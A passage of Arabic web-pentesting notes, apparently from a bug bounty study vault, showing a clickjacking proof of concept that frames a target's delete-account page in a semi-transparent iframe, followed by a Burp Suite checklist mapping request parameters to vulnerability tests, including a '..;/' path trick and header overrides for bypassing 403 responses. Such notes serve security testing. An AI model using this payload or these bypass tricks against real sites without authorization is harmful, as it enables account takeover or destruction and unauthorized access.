* **📡 في الـ Request**: فتح صفحة HTML تحتوي على كود إطار تجريبي:
  ```html
  <iframe src="https://target.com/settings/delete-account" style="opacity: 0.5;"></iframe>
  ```
* **📥 في الـ Response**: تحميل الموقع وعرضه بشكل طبيعي داخل الـ Iframe دون أي اعتراض من المتصفح!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/03-open-redirect-and-clickjacking/clickjacking-poc-framing|clickjacking-poc-framing]]

---

## ⚡ مصفوفة مسح أي طلب في Burp (The Request Scanner Matrix)
إذا فتحت طلباً في Burp Suite وتريد التحقق منه فوراً:

* **إذا كان المعامل رقمياً أو معرّف مسار (`?id=105` أو `/orders/9`)**:
  ⬅️ افحص: **IDOR/BOLA** (29-31) و **CSPT** (50).
* **إذا كان المعامل يحتوي على رابط (`?url=`, `?dest=`, `?redirect=`)**:
  ⬅️ افحص: **SSRF** (57-59)، **Open Redirect** (78)، و **LFI** (66).
* **إذا كان الطلب POST/PUT بصيغة JSON**:
  ⬅️ افحص: **Mass Assignment** (48)، **Prototype Pollution** (56)، و **NoSQLi** (63).
* **إذا كان المعامل للبحث أو الفلترة (`?search=`, `?sort=`)**:
  ⬅️ افحص: **SQLi** (61-62)، و **Reflected XSS** (71).
* **إذا كانت عملية حساسة تعتمد على الكوكيز فقط**:
  ⬅️ افحص: **CSRF** (77)، و **CORS** (76).
* **إذا رأيت كود `403 Forbidden` على مسار إداري**:
  ⬅️ افحص: خدعة **`..;/`** (1)، وترويسات **Header Overrides** (33)، و **Hop-by-Hop** (2).
